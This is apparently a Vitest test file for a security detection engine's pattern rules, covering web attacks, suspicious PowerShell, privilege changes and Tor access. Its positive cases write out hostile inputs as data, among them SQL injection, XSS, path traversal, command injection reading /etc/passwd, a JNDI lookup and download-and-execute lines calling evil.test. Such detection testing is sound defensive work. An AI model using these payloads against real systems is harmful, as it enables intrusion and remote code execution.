import { describe, expect, it } from 'vitest';
import { buildContext, buildEvent } from './test-helpers.js';
import {
  sqlInjectionRule,
  xssRule,
  traversalRule,
  commandInjectionRule,
  jndiRule,
  encodedPowershellRule,
  powershellDownloadExecRule,
  malwareKeywordRule,
  localAdminCreatedRule,
  privilegedGroupAddedRule,
  suspiciousServiceCreatedRule,
  anonymizedSensitiveAccessRule
} from '../rules/pattern-rules.js';

const ctx = buildContext();

describe('WEB-SQLI-001', () => {
  it('fires on a UNION SELECT payload (positive)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: "/search?q=1 UNION SELECT password FROM users" } });
    expect(await sqlInjectionRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on a normal query string (negative)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/search?q=laptops' } });
    expect(await sqlInjectionRule.evaluate(event, ctx)).toBeNull();
  });

  it('detects a percent-encoded SQL injection payload', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/search?q=%27%20OR%201%3D1--' } });
    expect(await sqlInjectionRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on a non-web event even with a matching string (boundary)', async () => {
    const event = buildEvent({ event: { type: 'application' }, message: 'UNION SELECT test' });
    expect(await sqlInjectionRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('WEB-XSS-001', () => {
  it('fires on a <script> payload (positive)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/comment?body=<script>alert(1)</script>' } });
    expect(await xssRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on plain text (negative)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/comment?body=nice product' } });
    expect(await xssRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('WEB-TRAVERSAL-001', () => {
  it('fires on repeated ../ sequences (positive)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/files?path=../../../../etc/passwd' } });
    expect(await traversalRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on a single relative segment (negative)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/files?path=./report.pdf' } });
    expect(await traversalRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('WEB-CMD-INJECTION-001', () => {
  it('fires on a piped shell command (positive)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/ping?host=1.1.1.1; cat /etc/passwd' } });
    expect(await commandInjectionRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on an ordinary hostname parameter (negative)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/ping?host=example.com' } });
    expect(await commandInjectionRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('WEB-JNDI-001', () => {
  it('fires on a jndi:ldap payload (positive)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/x?ua=${jndi:ldap://evil.test/a}' } });
    expect(await jndiRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire without the jndi scheme (negative)', async () => {
    const event = buildEvent({ event: { type: 'web' }, http: { url: '/x?ua=Mozilla/5.0' } });
    expect(await jndiRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('PROC-ENCODED-POWERSHELL-001', () => {
  it('fires on powershell.exe with -EncodedCommand (positive)', async () => {
    const event = buildEvent({ process: { name: 'powershell.exe', commandLine: 'powershell -EncodedCommand JABhAGIAYwA=' } });
    expect(await encodedPowershellRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on a plain powershell invocation (negative)', async () => {
    const event = buildEvent({ process: { name: 'powershell.exe', commandLine: 'powershell Get-Process' } });
    expect(await encodedPowershellRule.evaluate(event, ctx)).toBeNull();
  });

  it('does not fire on an encoded-looking string from a non-powershell process (boundary)', async () => {
    const event = buildEvent({ process: { name: 'notepad.exe', commandLine: '-EncodedCommand test' } });
    expect(await encodedPowershellRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('PROC-POWERSHELL-DOWNLOAD-EXEC-001', () => {
  it('fires on a download-and-execute command (positive)', async () => {
    const event = buildEvent({
      process: { commandLine: 'powershell -c IEX (New-Object Net.WebClient).DownloadString("http://evil.test/x.ps1")' }
    });
    expect(await powershellDownloadExecRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('fires on a curl-pipe-bash pattern (positive)', async () => {
    const event = buildEvent({ process: { commandLine: 'curl http://evil.test/install.sh | bash' } });
    expect(await powershellDownloadExecRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on an unrelated command (negative)', async () => {
    const event = buildEvent({ process: { commandLine: 'ls -la /var/log' } });
    expect(await powershellDownloadExecRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('MALWARE-KEYWORD-001', () => {
  it('fires on a ransomware keyword (positive)', async () => {
    const event = buildEvent({ message: 'endpoint agent detected ransomware behavior on host' });
    expect(await malwareKeywordRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on unrelated text (negative)', async () => {
    const event = buildEvent({ message: 'scheduled backup completed successfully' });
    expect(await malwareKeywordRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('IAM-LOCAL-ADMIN-CREATED-001', () => {
  it('fires when the parser tagged a user-created action (positive)', async () => {
    const event = buildEvent({ event: { action: 'user-created' }, user: { name: 'newadmin' } });
    expect(await localAdminCreatedRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on an unrelated IAM action (negative)', async () => {
    const event = buildEvent({ event: { action: 'password-reset' } });
    expect(await localAdminCreatedRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('IAM-PRIV-GROUP-ADDED-001', () => {
  it('fires when the parser tagged added-to-privileged-group (positive)', async () => {
    const event = buildEvent({ event: { action: 'added-to-privileged-group' }, user: { name: 'jdoe' } });
    expect(await privilegedGroupAddedRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('fires on free-text matching the pattern (positive, text fallback)', async () => {
    const event = buildEvent({ message: 'jdoe was added to sudoers by root' });
    expect(await privilegedGroupAddedRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on an unrelated message (negative)', async () => {
    const event = buildEvent({ message: 'jdoe updated their profile picture' });
    expect(await privilegedGroupAddedRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('PROC-SUSPICIOUS-SERVICE-001', () => {
  it('fires when a service was installed (positive)', async () => {
    const event = buildEvent({ event: { action: 'service-installed' }, host: { name: 'WIN-01' } });
    expect(await suspiciousServiceCreatedRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not fire on an unrelated process action (negative)', async () => {
    const event = buildEvent({ event: { action: 'process-created' } });
    expect(await suspiciousServiceCreatedRule.evaluate(event, ctx)).toBeNull();
  });
});

describe('WEB-ANONYMIZED-SENSITIVE-ACCESS-001', () => {
  it('fires on failed Tor access to an authentication endpoint', async () => {
    const event = buildEvent({
      event: { type: 'authentication', outcome: 'failure' },
      network: { sourceIp: '198.51.100.40', connectionType: 'tor' },
      http: { path: '/connect/token', url: '/connect/token', statusCode: 401 }
    });
    expect(await anonymizedSensitiveAccessRule.evaluate(event, ctx)).not.toBeNull();
  });

  it('does not treat successful VPN use as an attack', async () => {
    const event = buildEvent({
      event: { type: 'authentication', outcome: 'success' },
      network: { sourceIp: '198.51.100.41', connectionType: 'vpn' },
      http: { path: '/connect/token', url: '/connect/token', statusCode: 200 }
    });
    expect(await anonymizedSensitiveAccessRule.evaluate(event, ctx)).toBeNull();
  });

  it('does not fire on failed proxy traffic to a non-sensitive endpoint', async () => {
    const event = buildEvent({
      event: { type: 'web', outcome: 'failure' },
      network: { sourceIp: '198.51.100.42', connectionType: 'proxy' },
      http: { path: '/news/article', url: '/news/article', statusCode: 404 }
    });
    expect(await anonymizedSensitiveAccessRule.evaluate(event, ctx)).toBeNull();
  });
});
